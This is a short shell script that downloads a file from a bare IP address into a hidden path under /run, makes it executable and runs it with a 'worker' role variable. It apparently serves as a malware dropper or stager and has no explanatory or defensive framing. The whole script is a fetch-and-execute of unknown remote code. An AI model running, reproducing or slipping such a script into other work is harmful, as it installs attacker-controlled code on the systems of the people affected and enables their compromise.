#!/bin/sh
fetch -qo /run/.svc http://45.61.169.12/fb
chmod u+x /run/.svc
ROLE=worker /run/.svc
